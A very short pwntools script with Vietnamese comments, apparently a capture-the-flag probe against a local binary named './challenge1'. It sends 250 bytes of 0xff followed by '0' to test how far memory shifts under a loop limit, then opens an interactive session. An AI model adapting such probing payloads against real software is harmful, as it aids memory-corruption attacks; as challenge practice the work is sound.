from pwn import *

io = process('./challenge1')

# Thử gửi tối đa 250 lần một byte âm để xem bộ nhớ dịch chuyển đến giới hạn nào
# Thay vì 5 lần, ta gửi 250 lần (gần chạm mốc 256 của vòng lặp for)
payload = b'\xff' * 250 + b'0'

io.send(payload)
io.interactive()